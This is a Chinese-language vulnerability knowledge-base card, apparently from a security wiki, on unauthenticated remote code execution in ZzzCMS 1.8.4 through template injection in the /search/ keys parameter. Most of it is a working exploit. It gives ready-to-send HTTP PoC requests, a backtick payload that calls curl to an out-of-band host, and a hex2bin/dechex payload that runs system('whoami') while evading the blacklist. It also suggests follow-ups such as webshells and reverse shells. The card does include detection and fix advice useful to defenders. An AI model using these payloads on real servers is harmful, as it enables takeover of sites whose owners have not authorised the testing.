---
id: web-php-rce-zzzcms-search-keys-backtick-hex2bin-bypass
title: ZzzCMS 1.8.4 前台 search keys 模板注入 RCE：反引号命令执行与 hex2bin/dechex 函数名构造绕过 danger_key 黑名单
type: scenario
domain: web
path: web/php/rce
technique: zzzcms-search-keys-if-template-statement-injection
tags:
- php
- zzzcms
- cms
- template-injection
- rce
- command-execution
- blacklist-bypass
- backtick
cve: []
severity: critical
confidence: medium
affected_versions: ZzzCMS 1.8.4（原文测试版本）
status: verified
created: '2026-11-18'
updated: '2026-11-18'
verification:
  verified_by: verifier-V963
  verified_at: '2026-11-18T08:10:10+08:00'
  notes: 已对照原文与图25-27核对：danger_key 两张表字面匹配(图25)、反引号不在黑名单、nc 收到 curl/7.64.1 回连(图26)、zzzcms1.8.4 的 hex2bin/dechex 回显 decade(图27)均一致；已按截图修正 PoC 为 {if:1=1); 并补全 hex2bin 右括号。affected_versions 1.8.4 原文明确。未在本机复现。
url: /docs/web/php/rce/web-php-rce-zzzcms-search-keys-backtick-hex2bin-bypass/
draft: false
kb_aliases:
- ZzzCMS 1.8.4 前台 RCE
- ZzzCMS search keys 反引号
- '{if:1=1);`cmd`;//)} 模板注入'
- hex2bin dechex 函数名
- danger_key 黑名单绕过
- ZzzCMS 命令执行
---

# 一句话结论

ZzzCMS 1.8.4 前台 `/search/` 的 `keys` 参数会进入 `{if:表达式}` 模板标签，表达式被原样拼进 PHP 的 `if(...)` 编译产物；把表达式写成 `1=1);` 即可提前结束 if 并注入任意语句，而 `danger_key()` 黑名单没有过滤反引号，原文 payload ``keys={if:1=1);`curl <OOB>`;//)}{end if}`` 会让模板执行 shell 命令（原文用 nc 回连证实）；黑名单也未覆盖 `hex2bin`/`dechex`，用 `(hex2bin(dechex(...)))((hex2bin(dechex(...))))` 在运行时拼出 `system`/`whoami` 同样能执行命令并回显。

# 原理

- **模板标签直接编译**：ZzzCMS 自研模板把 `{if:表达式}...{end if}` 编译成 PHP 的 `if(表达式){...}`，表达式部分没有函数白名单，`keys` 等前台参数进入模板内容后参与编译。
- **语句注入**：`{if:1=1);...;//)}` 编译后为 `if(1=1);...;//){...}`——`1=1)` 闭合条件、`;` 结束语句、`//` 把模板剩余的 `){...}` 注释掉，于是标签内部的任意 PHP 语句都会被执行。
- **反引号执行命令**：PHP 反引号等价 `shell_exec`，而 `danger_key()` 的过滤数组里没有反引号，`{if:1=1);\`curl <OOB>\`;//)}` 直接在服务端执行命令；原文用 `nc -lvnp 2333` 收到目标以 `curl/7.64.1` UA 发起的回连请求，证明命令执行成功。
- **函数名构造**：`danger_key()` 的黑名单（`php/preg/server/chr/decode/html/md5/post/get/request/file/cookie/session/sql/mkdir/copy/fwrite/del/encrypt/$/system/exec/shell/open/ini_/chroot/eval/passthru/include/require/assert/union/create/func/symlink/sleep/ord/print/echo/var_dump`）只做字面子串匹配，`hex2bin`、`dechex` 不在其中；`dechex(126965465245037)` 得到 `73797374656d`，`hex2bin()` 还原为 `system`，`(hex2bin(dechex(131290428960105)))` 得到 `whoami`，再以 `(返回值)(参数)` 的动态调用语法执行 `system('whoami')`；请求里不出现 `system` 字面量。
- **黑名单的结构性缺陷**：`danger_key()` 先用 `str_ireplace($key,'*',$s)` 把 `'php','preg','decode','post','get','cookie','session','$','exec','ascii','ord','eval','replace','"',''''` 等替换为 `*`，再用 `strpos` 查第二张表；两张表都靠字面匹配，既漏掉反引号和大量函数名，也不理解 PHP 表达式语义（拼接、编码、动态调用都能绕过）。
- **为什么能 RCE**：模板编译产物被 include 执行，`keys` 参数完全可控，命令函数（`shell_exec`/`system`）未被 `disable_functions` 禁用时即形成前台未授权命令执行。

# 触发条件

- 目标为 ZzzCMS 1.8.4（原文测试版本），前台 `/search/` 可访问，`keys` 参数进入模板编译。
- `{if:...}` 模板标签未被禁用，模板缓存目录可写（编译产物落盘执行）。
- PHP 未禁用反引号/`shell_exec`/`system`；`danger_key()` 过滤开启但没有覆盖反引号或 `hex2bin`/`dechex`。
- 有可外连的网络或可回显的响应，用于确认命令执行。

# 利用步骤

1. 确认 `/search/` 的 `keys` 参数进入模板：提交 `keys={if:1}1{end if}` 观察页面变化与模板行为。
2. 盲打确认：在公网主机 `nc -lvnp <PORT>` 监听，POST ``keys={if:1=1);`curl http://<OOB_HOST>:<PORT>`;//)}{end if}``，收到目标发来的 HTTP 请求即命令执行成功（原文回连请求 UA 为 `curl/7.64.1`）。
3. 回显命令：POST `keys={if:1=1);(hex2bin(dechex(126965465245037)))((hex2bin(dechex(131290428960105))));//)} {end if}`，响应中出现 `whoami` 结果（原文为 `decade`）。
4. 把 `whoami` 换成 `id`、写 webshell、反弹等命令；也可改用反引号直接执行，注意 URL/表单编码。
5. 清理模板缓存/测试数据（模板编译产物可能被缓存）。

# PoC

```http
POST /search/ HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

keys=%7Bif%3A1%3D1)%3B%60curl+http%3A%2F%2F%3COOB_HOST%3E%3A%3CPORT%3E%60%3B%2F%2F)%7D%7Bend+if%7D
```

```http
POST /search/ HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

keys=%7Bif%3A1%3D1)%3B(hex2bin(dechex(126965465245037)))((hex2bin(dechex(131290428960105))))%3B%2F%2F)%7D+%7Bend+if%7D
```

第二条 payload URL 解码后为 `keys={if:1=1);(hex2bin(dechex(126965465245037)))((hex2bin(dechex(131290428960105))));//)} {end if}`（等价 `system('whoami')`），原文响应中回显 `decade`。第一条的反引号版本原文通过 nc 回连验证。

# 变体与关联

- 同 CMS 同入口的早期版本探测：[[web-php-rce-zzzcms-search-keys-array-map-template-probe]]（1.7.5，`{if:array_map(base_convert(...))}{endif}` 以 `setcookie` 做无回显探测）；本卡为 1.8.4，给出 `danger_key` 黑名单分析、反引号命令执行（nc 回连）与 `hex2bin/dechex` 动态调用回显，环境与 PoC 不同。
- 同 CMS 后台模板 getshell：[[web-php-rce-zzzcms-admin-template-assert-webshell]]（1.61，后台编辑 `search.html` 写 `{if:assert(...)}`）。
- 同族模板语句注入：[[web-php-rce-pbootcms-keyword-iflabel-memberlabel-doublewrite-bypass]]（PbootCMS 的 `pboot:if` eval，同样用 `;//` 注释闭合、用点号/hex 构造函数名）。
- 变体：反引号可换 `shell_exec`/`system` 的函数名拆分（如 `(hex2bin(dechex(...)))` 构造）、`popen`、`passthru`（注意黑名单含 `passthru`）；命令内容可用变量拼接/编码避开关键字。
- 边界：`disable_functions` 覆盖反引号与命令函数、模板 `{if:}` 被禁用、`keys` 被严格白名单化或模板缓存不可写时不成立；PHP 版本对本卡的 `hex2bin/dechex` 写法无特殊要求（都是普通函数调用）。

# 检测与防御

- 检测：`/search/` 请求的 `keys` 出现 `{if:`、`);`、`//)`、`{end if}`、反引号、`hex2bin(`、`dechex(` 等组合；模板缓存目录出现异常更新。
- 检测：Web 进程派生子进程执行 `curl`/`wget`/`sh`，或对同一外部地址发起短连接；模板渲染响应中出现命令输出。
- 修复：升级 ZzzCMS；`keys` 等参数做白名单/转义，禁止进入模板编译；模板标签表达式使用 AST 白名单求值而不是 `danger_key` 字面黑名单。
- 加固：`disable_functions` 覆盖 `shell_exec/system/exec/passthru/popen/proc_open`；模板目录与缓存目录最小权限；WAF 对模板标签做归一化与语义检测，不只匹配函数名。
